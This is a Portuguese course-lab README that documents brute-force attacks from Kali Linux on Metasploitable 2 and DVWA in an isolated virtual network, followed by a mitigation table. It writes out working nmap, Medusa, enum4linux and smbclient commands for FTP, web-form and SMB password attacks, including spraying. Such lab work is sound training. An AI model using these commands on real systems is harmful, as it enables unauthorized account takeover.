# Simulação de Ataque de Força Bruta com Medusa e Kali Linux

> Projeto prático da DIO: configuração de laboratório com duas máquinas virtuais, Kali Linux e Metasploitable 2, execução de ataques simulados e documentação de mitigações.



## Objetivo

Demonstrar na prática como ataques de força bruta funcionam em diferentes serviços, utilizando a partir do Kali Linux as ferramentas Medusa, Nmap, entre outras, contra alvos controlados (Metasploitable 2), e registrar as contramedidas recomendadas.



##  Ambiente de Laboratório

| Componente                     | Função                       | IP (rede host-only) |
|--------------------------------|------------------------------|---------------------|
| Kali Linux                     | Atacante (Medusa, wordlists) | 192.168.56.102      |
| Metasploitable 2               | Alvo: FTP, SMB, SSH, etc.    | 192.168.56.101      |
| DVWA (Damn Vulnerable Web App) | Alvo: formulário web (HTTP)  | 192.168.56.102:80   |

Rede: VirtualBox → Host-only Adapter (vboxnet0)  
Isolamento: Sem acesso à internet — ambiente 100% controlado.



##  Estrutura do Repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
├── scripts/
│   ├── ftp-brute.sh
│   ├── dvwa-brute.sh
│   └── smb-spray.sh
├── images/
│   ├── rede-host-only.png
│   ├── medusa-ftp-sucesso.png
│   ├── dvwa-login-brute.png
│   └── smb-enum-usuarios.png
└── docs/
    ├── comandos-completos.md
    └── mitigacoes.md



##  Cenários Testados

### 1. Força Bruta em FTP (Metasploitable 2)

**Comando:**

nmap -sV -p 21,22,80,445,139 192.168.56.101

ftp 192.168.56.101

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
# criação da wordlist de usuários.

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
# criação da wordlist de senhas.

## ATAQUE

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6


Resultado:
Credencial válida encontrada: `user: msfadmin - password: msfadmin`  

ftp 192.168.56.101 - usando as credenciais obtidas, o acesso foi realizado.



2. Brute Force em Formulário Web (DVWA - Brute Force Module)

Comando:

Criação de Word lists para usuário e senha.

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6

# Durante o teste, a ferramenta retornou avisos de parâmetros inválidos:
WARNING: Invalid method: PAGE
WARNING: Invalid method: FORM
WARNING: Invalid method: FAIL=Login failed
Ao ignorar o filtro de falha, acabou por gerar diversos falsos positivos.

# Após algumas tentativas acabou retornando as credenciais válidas user: admin e senha: password, garantindo acesso ao site e permitindo acesso a formulários e bancos de dados.




3. Ataque em cadeia, Enumeração SMB e Password Spraying (Metasploitable 2)

Simulação de invasão de uma rede interna SMB - Simulando um ambiente corporativo mal configurado, se aproveitando de usuários que utilizam senhas fracas ou previsíveis, utilizando a ferramenta ENUM4LINUX

**Enumeração de usuários:**

enum4linux -a 192.168.56.101 | tee enum4_output.txt
# Com esse comando são listados os nomes de usuários do sistema, além de diversas outras informações. Todos os dados são salvos no arquivo enum4_output.txt. Com base nos nomes de usuários encontrados, criaremos uma word list para usuários e outra para senhas.

echo -e "user\nmsfadmin\nservice" > smb_users.txt

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

**Ataque**

medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
# O comando retorna dentro das tentativas ACCOUNT FOUND para user: msfadmin e password: msfadmin

smbclient -L //192.168.56.101 -U msfadmin
# Com esse comando o sistema pede a senha capturada anteriormente e permite o acesso ao sistema.




##  Mitigações Recomendadas

| Vetor          | Mitigação                                                                                      |
|----------------|------------------------------------------------------------------------------------------------|
| **FTP**        | Desativar FTP; usar SFTP/SCP; bloquear acesso externo; fail2ban; contas com senhas fortes.     |
| **Web (DVWA)** | Rate limiting; CAPTCHA; bloqueio de conta após N falhas; logs de tentativas; senhas complexas. |
| **SMB**        | Desativar SMBv1; restringir acesso à porta 445 (firewall); políticas de senha forte; account lockout; monitoramento de autenticação falha (Event ID 4625). |




##  Wordlists Utilizadas

# users.txt, pass.txt, smb_users.txt, senhas_spray.txt, user_list.txt, pass_list.txt, user_list_web.txt e pass_list_web.txt.

# Wordlists simples para fins didáticos, utilizadas nas práticas.
